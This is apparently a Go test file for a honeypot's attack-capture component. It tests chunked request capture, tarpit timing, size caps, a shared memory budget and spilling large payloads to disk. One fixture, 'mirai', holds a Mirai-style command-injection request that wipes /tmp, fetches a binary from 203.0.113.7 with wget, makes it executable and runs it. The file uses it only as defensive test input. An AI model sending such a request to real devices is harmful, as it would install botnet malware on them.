package honeypot

import (
	"bytes"
	"context"
	"net"
	"os"
	"path/filepath"
	"sync"
	"testing"
	"time"
)

// tcpPair returns the server side of a loopback TCP connection and the client side.
func tcpPair(t *testing.T) (server, client net.Conn) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	accepted := make(chan net.Conn, 1)
	go func() {
		c, _ := ln.Accept()
		accepted <- c
	}()
	client, err = net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	server = <-accepted
	if server == nil {
		t.Fatal("accept failed")
	}
	t.Cleanup(func() { server.Close(); client.Close() })
	return server, client
}

func writeChunks(c net.Conn, gap time.Duration, chunks ...[]byte) {
	for i, ch := range chunks {
		if i > 0 {
			time.Sleep(gap)
		}
		c.Write(ch)
	}
}

func testCapture(h *Honeypot, now time.Time, firstByteWait, hold time.Duration, tarpitDelay time.Duration) captureParams {
	return captureParams{
		tarpitDelay:       tarpitDelay,
		idle:              h.config.CaptureIdle,
		maxBytes:          h.config.CaptureMaxBytes,
		firstByteDeadline: now.Add(firstByteWait),
		holdDeadline:      now.Add(hold),
		budget:            h.captureBudget,
	}
}

var mirai = [][]byte{
	[]byte("GET /board.cgi?cmd=cd+/tmp;rm+-rf+*;wge"),
	[]byte("t+http://203.0.113.7/mips;chmod+777+mips;./mips HTTP/1.1\r\n"),
	[]byte("Host: 198.51.100.1\r\nUser-Agent: Hello\r\n\r\n"),
}

func TestCaptureChunkedRequest(t *testing.T) {
	h := New(Config{CaptureIdle: 400 * time.Millisecond})
	server, client := tcpPair(t)
	go writeChunks(client, 100*time.Millisecond, mirai...)

	got, release := collectPrefix(context.Background(), server, testCapture(h, time.Now(), 5*time.Second, 2*time.Minute, 0))
	defer release()
	want := bytes.Join(mirai, nil)
	if !bytes.Equal(got, want) {
		t.Fatalf("captured %d bytes %q, want %d", len(got), got, len(want))
	}
}

// Production truncated Mirai loaders at 39 bytes because the tarpit drained one
// byte per delay until the connection lifetime ran out (2m / 3s = 39 reads).
// Scaled down: 1s hold at 50ms/byte would previously keep about 19 bytes.
func TestCaptureChunkedRequestUnderTarpitKeepsHold(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond})
	server, client := tcpPair(t)
	go writeChunks(client, 100*time.Millisecond, mirai...)

	start := time.Now()
	got, release := collectPrefix(context.Background(), server, testCapture(h, start, time.Second, time.Second, 50*time.Millisecond))
	defer release()
	if want := bytes.Join(mirai, nil); !bytes.Equal(got, want) {
		t.Fatalf("captured %d bytes, want %d: %q", len(got), len(want), got)
	}
	if held := time.Since(start); held < 900*time.Millisecond {
		t.Fatalf("tarpit released the socket after %v, expected it held until the hold deadline", held)
	}
}

func TestCaptureLargeUploadInChunks(t *testing.T) {
	h := New(Config{CaptureIdle: 500 * time.Millisecond, CaptureMaxBytes: MaxCaptureMaxBytes})
	server, client := tcpPair(t)
	upload := bytes.Repeat([]byte("\x7fELF-dropper-"), 900<<10/13)
	go func() {
		for off := 0; off < len(upload); off += 64 << 10 {
			end := min(off+64<<10, len(upload))
			client.Write(upload[off:end])
			time.Sleep(10 * time.Millisecond)
		}
	}()

	got, release := collectPrefix(context.Background(), server, testCapture(h, time.Now(), 5*time.Second, 2*time.Minute, 0))
	defer release()
	if !bytes.Equal(got, upload) {
		t.Fatalf("captured %d of %d bytes", len(got), len(upload))
	}
}

func TestCaptureStopsAtCap(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond, CaptureMaxBytes: 32 << 10})
	server, client := tcpPair(t)
	go client.Write(bytes.Repeat([]byte("A"), 100<<10))

	got, release := collectPrefix(context.Background(), server, testCapture(h, time.Now(), 5*time.Second, 2*time.Minute, 0))
	defer release()
	if len(got) != 32<<10 {
		t.Fatalf("captured %d bytes, want cap %d", len(got), 32<<10)
	}
}

func TestCaptureSilentClient(t *testing.T) {
	h := New(Config{CaptureIdle: 100 * time.Millisecond})
	server, _ := tcpPair(t)

	start := time.Now()
	got, release := collectPrefix(context.Background(), server, testCapture(h, start, 400*time.Millisecond, 2*time.Minute, 0))
	release()
	if len(got) != 0 {
		t.Fatalf("silent client produced %q", got)
	}
	// The first-byte wait governs a silent client, not the shorter idle timeout.
	if waited := time.Since(start); waited < 350*time.Millisecond || waited > 2*time.Second {
		t.Fatalf("waited %v for a silent client, want about 400ms", waited)
	}
}

func TestCaptureClientClosesAfterSending(t *testing.T) {
	h := New(Config{CaptureIdle: 5 * time.Second})
	server, client := tcpPair(t)
	go func() {
		writeChunks(client, 50*time.Millisecond, mirai...)
		client.Close()
	}()

	start := time.Now()
	got, release := collectPrefix(context.Background(), server, testCapture(h, start, 5*time.Second, 2*time.Minute, 0))
	defer release()
	if !bytes.Equal(got, bytes.Join(mirai, nil)) {
		t.Fatalf("captured %q", got)
	}
	if time.Since(start) > 2*time.Second {
		t.Fatal("EOF should end the capture without waiting for the idle timeout")
	}
}

func TestCaptureBudgetFallsBackToFloorAndIsReleased(t *testing.T) {
	const budget = 256 << 10
	h := New(Config{CaptureIdle: 300 * time.Millisecond, CaptureMaxBytes: MaxCaptureMaxBytes, CaptureBudgetBytes: budget})
	upload := bytes.Repeat([]byte("B"), 200<<10)
	capture := func() ([]byte, func()) {
		server, client := tcpPair(t)
		go client.Write(upload)
		return collectPrefix(context.Background(), server, testCapture(h, time.Now(), 5*time.Second, 2*time.Minute, 0))
	}

	first, releaseFirst := capture()
	if len(first) != len(upload) {
		t.Fatalf("first upload captured %d of %d with the budget free", len(first), len(upload))
	}

	// The first payload is still held, so concurrent uploads find the budget
	// spent and keep only the floor plus whatever was left over.
	const conns = 6
	var wg sync.WaitGroup
	var mu sync.Mutex
	var releases []func()
	for i := 0; i < conns; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			got, release := capture()
			if used := h.captureBudget.inUse(); used > budget {
				t.Errorf("budget overrun: %d > %d", used, budget)
			}
			if len(got) < captureFloorBytes || len(got) >= len(upload) {
				t.Errorf("later upload captured %d bytes, want floor-limited", len(got))
			}
			mu.Lock()
			releases = append(releases, release)
			mu.Unlock()
		}()
	}
	wg.Wait()
	if used := h.captureBudget.inUse(); used == 0 || used > budget {
		t.Fatalf("budget in use before release = %d", used)
	}

	releaseFirst()
	for _, r := range releases {
		r()
	}
	if used := h.captureBudget.inUse(); used != 0 {
		t.Fatalf("budget not released: %d bytes still reserved", used)
	}

	again, release := capture()
	release()
	if len(again) != len(upload) {
		t.Fatalf("after release captured %d of %d", len(again), len(upload))
	}
}

func TestCaptureDefaults(t *testing.T) {
	h := New(Config{})
	if h.config.CaptureIdle != DefaultCaptureIdle || h.config.CaptureMaxBytes != DefaultCaptureMaxBytes || h.captureBudget.limit != DefaultCaptureBudgetBytes {
		t.Fatalf("defaults not applied: %+v budget=%d", h.config, h.captureBudget.limit)
	}
	h = New(Config{CaptureMaxBytes: 100})
	if h.config.CaptureMaxBytes != captureFloorBytes {
		t.Fatalf("cap below floor should rise to the floor, got %d", h.config.CaptureMaxBytes)
	}
	h.SetCaptureMaxBytes(10 << 20)
	if h.config.CaptureMaxBytes != MaxCaptureMaxBytes {
		t.Fatalf("cap above 1 MiB should clamp, got %d", h.config.CaptureMaxBytes)
	}
	h.SetCaptureMaxBytes(MaxCaptureMaxBytes / 2)
	if h.config.CaptureMaxBytes != MaxCaptureMaxBytes/2 {
		t.Fatalf("in-range cap changed to %d", h.config.CaptureMaxBytes)
	}
}

// The default customer cap keeps 16 KiB of a larger upload.
func TestCaptureDefaultCapIs16KiB(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond})
	server, client := tcpPair(t)
	go client.Write(bytes.Repeat([]byte("C"), 64<<10))
	got, release := collectPrefix(context.Background(), server, testCapture(h, time.Now(), 5*time.Second, 2*time.Minute, 0))
	release()
	if len(got) != 16<<10 {
		t.Fatalf("captured %d bytes, want 16 KiB", len(got))
	}
}

// End to end through handleConnection: the recorded attack carries the whole
// request and its true size, and the budget is back to zero once handled.
func TestHandleConnectionRecordsFullPayload(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond, Tier: "pro"})
	server, client := tcpPair(t)
	go writeChunks(client, 100*time.Millisecond, mirai...)

	got := make(chan *Attack, 1)
	h.SetAttackHandler(func(a *Attack) { got <- a })
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	go h.handleAttacks(ctx)

	h.handleConnection(ctx, server, 80)
	a := <-got
	want := bytes.Join(mirai, nil)
	if a.PayloadSize != len(want) || a.PayloadASCII != string(want) {
		t.Fatalf("payload_size=%d ascii=%q", a.PayloadSize, a.PayloadASCII)
	}
	time.Sleep(50 * time.Millisecond)
	if used := h.captureBudget.inUse(); used != 0 {
		t.Fatalf("budget still holds %d bytes after the attack was handled", used)
	}
}

func collectPrefix(ctx context.Context, conn net.Conn, p captureParams) ([]byte, func()) {
	c := collectPayload(ctx, conn, p)
	return c.payload, c.release
}

func spillParams(h *Honeypot, limit int64, dir string) captureParams {
	p := testCapture(h, time.Now(), 5*time.Second, 2*time.Minute, 0)
	p.maxBytes = int(min(limit, MaxCaptureMaxBytes))
	p.limit, p.spillDir, p.spillName = limit, dir, "203.0.113.9-80"
	return p
}

// An operator limit above what the platform accepts keeps the first 1 MiB in
// memory for the platform and the whole stream, up to the limit, on disk.
func TestCaptureSpillsAboveMemoryCapToLimit(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond})
	dir := t.TempDir()
	upload := make([]byte, 3<<20)
	for i := range upload {
		upload[i] = byte(i * 7)
	}
	server, client := tcpPair(t)
	go client.Write(upload)

	const limit = 2<<20 + 123
	got := collectPayload(context.Background(), server, spillParams(h, limit, dir))
	defer got.release()

	if !bytes.Equal(got.payload, upload[:MaxCaptureMaxBytes]) {
		t.Fatalf("memory prefix is %d bytes, want the first %d", len(got.payload), MaxCaptureMaxBytes)
	}
	if got.total != limit || got.spillPath == "" {
		t.Fatalf("total %d path %q, want %d and a file", got.total, got.spillPath, limit)
	}
	file, err := os.ReadFile(got.spillPath)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(file, upload[:limit]) {
		t.Fatalf("file holds %d bytes, want the first %d of the stream", len(file), limit)
	}
	if fi, _ := os.Stat(got.spillPath); fi.Mode().Perm() != 0o600 {
		t.Fatalf("spill file mode %v, want 0600", fi.Mode().Perm())
	}
}

// A payload that fits in memory never creates a file, even with a big limit.
func TestCaptureSmallPayloadDoesNotSpill(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond})
	dir := t.TempDir()
	server, client := tcpPair(t)
	go writeChunks(client, 50*time.Millisecond, mirai...)

	got := collectPayload(context.Background(), server, spillParams(h, 15<<20, dir))
	defer got.release()
	if got.spillPath != "" || !bytes.Equal(got.payload, bytes.Join(mirai, nil)) {
		t.Fatalf("spill %q, payload %q", got.spillPath, got.payload)
	}
	if entries, _ := os.ReadDir(dir); len(entries) != 0 {
		t.Fatalf("%d files written for a small payload", len(entries))
	}
}

// An operator limit below the 16 KiB default is honoured, not raised to it.
func TestCaptureLimitBelowFloor(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond})
	server, client := tcpPair(t)
	go client.Write(bytes.Repeat([]byte("x"), 64<<10))

	got := collectPayload(context.Background(), server, spillParams(h, 4<<10, t.TempDir()))
	defer got.release()
	if len(got.payload) != 4<<10 || got.spillPath != "" {
		t.Fatalf("kept %d bytes, spill %q; want 4096 and no file", len(got.payload), got.spillPath)
	}
}

// When the file cannot be created, capture falls back to the memory prefix.
func TestCaptureSpillFailureKeepsPrefix(t *testing.T) {
	h := New(Config{CaptureIdle: 300 * time.Millisecond})
	blocker := filepath.Join(t.TempDir(), "file")
	os.WriteFile(blocker, nil, 0o600)
	server, client := tcpPair(t)
	go client.Write(bytes.Repeat([]byte("y"), 2<<20))

	got := collectPayload(context.Background(), server, spillParams(h, 15<<20, filepath.Join(blocker, "payloads")))
	defer got.release()
	if len(got.payload) != MaxCaptureMaxBytes || got.spillPath != "" {
		t.Fatalf("kept %d bytes, spill %q", len(got.payload), got.spillPath)
	}
}
